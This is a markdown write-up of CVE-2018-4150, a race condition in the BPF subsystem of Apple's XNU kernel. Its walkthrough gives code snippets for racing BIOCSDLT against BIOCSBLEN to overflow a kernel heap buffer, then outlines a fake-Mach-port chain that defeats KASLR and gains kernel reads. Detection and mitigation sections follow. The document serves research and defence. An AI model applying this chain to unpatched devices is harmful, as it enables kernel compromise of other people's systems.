# bpf-filter-poc (CVE-2018-4150)

> A race condition in XNU's BPF subsystem between `BIOCSDLT` and `BIOCSBLEN` ioctls allows increasing the recorded buffer length without reallocating the backing buffer, yielding a linear heap overflow exploitable for kernel code execution on iOS/macOS.

## Mechanism

!!! note
    The XNU kernel's Berkeley Packet Filter implementation (`bpf.c`) manages per-interface capture buffers whose size is controlled via the `BIOCSBLEN` ioctl. A separate ioctl, `BIOCSDLT`, changes the data-link type associated with a BPF descriptor. The two paths share state but were not properly synchronised.

    The exploitable invariant: **`BIOCSDLT` can update the stored buffer-length field to a value derived from the new DLT header size while `BIOCSBLEN` is concurrently executing, causing the kernel to record a length that exceeds the actual heap allocation.** Subsequent packet reception copies data up to the (now-inflated) recorded length, writing linearly past the end of the allocated buffer and into adjacent heap metadata or objects.

    The bug was credited to @cmwdotme (Chris Wade / Corellium) and assigned CVE-2018-4150. It affects iOS before 11.3, macOS before 10.13.4, tvOS before 11.3, and watchOS before 4.3. The publicly available PoC (littlelailo / Jailbreaks) is incomplete and targets devices without SMAP.

## Walkthrough

**Step 1 – Open BPF device and attach interface**

```objc
int bpf_fd = open("/dev/bpf0", O_RDWR);

// BIOCSETIF attaches a network interface to the descriptor
struct ifreq ifr;
strncpy(ifr.ifr_name, "en0", IFNAMSIZ);
ioctl(bpf_fd, BIOCSETIF, &ifr);

// BIOCIMMEDIATE: deliver packets as they arrive
int one = 1;
ioctl(bpf_fd, BIOCIMMEDIATE, &one);
```

**Step 2 – Set initial buffer length**

```objc
u_int buf_len = 4096;
ioctl(bpf_fd, BIOCSBLEN, &buf_len);
// Kernel allocates a 4096-byte heap buffer; records length = 4096
```

**Step 3 – Race BIOCSDLT against BIOCSBLEN**

```objc
// Thread A: repeatedly switch DLT (triggers length recalculation)
while (racing) {
    ioctl(bpf_fd, BIOCSDLT, &dlt_val);
}

// Thread B: concurrently increase buffer length
while (racing) {
    u_int new_len = 65536;
    ioctl(bpf_fd, BIOCSBLEN, &new_len);
}
// Win condition: kernel records length=65536 but retains 4096-byte allocation
```

**Step 4 – Trigger overflow via packet reception**

```objc
// Send a raw IP packet sized to overflow the undersized buffer
// Kernel copies up to the recorded (large) length → heap overflow
send_rip_packet(raw_sock, payload, sizeof(payload));
```

The overflow writes past the BPF buffer into a subsequent out-of-line (OOL) ports array on the heap, injecting a pointer to a fake Mach port in user space.

**Step 5 – Fake Mach port → KASLR defeat → kernel task port**

```
Receive OOL ports message → obtain send right to fake Mach port
Convert fake port to clock port → clock_sleep_trap() brute-forces kernel image pointer
Scan backwards from leaked pointer to locate kernel text base (breaks KASLR)
Convert fake port to fake task port → pid_for_task() enables arbitrary kernel reads
```

!!! warning
    The publicly released PoC stops before constructing a full fake kernel task port. The researchers note the remaining step is "straightforward" once the above primitives are in place, but no public complete exploit has been released.

## Detection

- Concurrent `BIOCSDLT` + `BIOCSBLEN` ioctl sequences from the same file descriptor in a tight loop are anomalous for legitimate packet-capture applications.
- Kernel crash reports referencing `bpf_setdlt` or `bpf_allocbufs` stackframes indicate exploitation attempts.

## Mitigation

- Apple patched CVE-2018-4150 in iOS 11.3 / macOS 10.13.4 by adding proper locking around BPF buffer-length updates so that DLT changes and length modifications are serialised.
- Restricting `/dev/bpf*` to root or to the `com.apple.security.network.packet-filter` entitlement (as enforced on iOS) removes the attack surface for sandboxed processes entirely.

## References

- [NVD: CVE-2018-4150](https://nvd.nist.gov/vuln/detail/cve-2018-4150)
- [littlelailo / incomplete-exploit-for-CVE-2018-4150-bpf-filter-poc (GitHub)](https://github.com/littlelailo/incomplete-exploit-for-CVE-2018-4150-bpf-filter-poc-)
- [Jailbreaks/CVE-2018-4150 PoC source (GitHub)](https://github.com/Jailbreaks/CVE-2018-4150/blob/master/CVE-2018-4150.c)
- [Project Zero: A Survey of Recent iOS Kernel Exploits](https://projectzero.google/2020/06/a-survey-of-recent-ios-kernel-exploits.html)
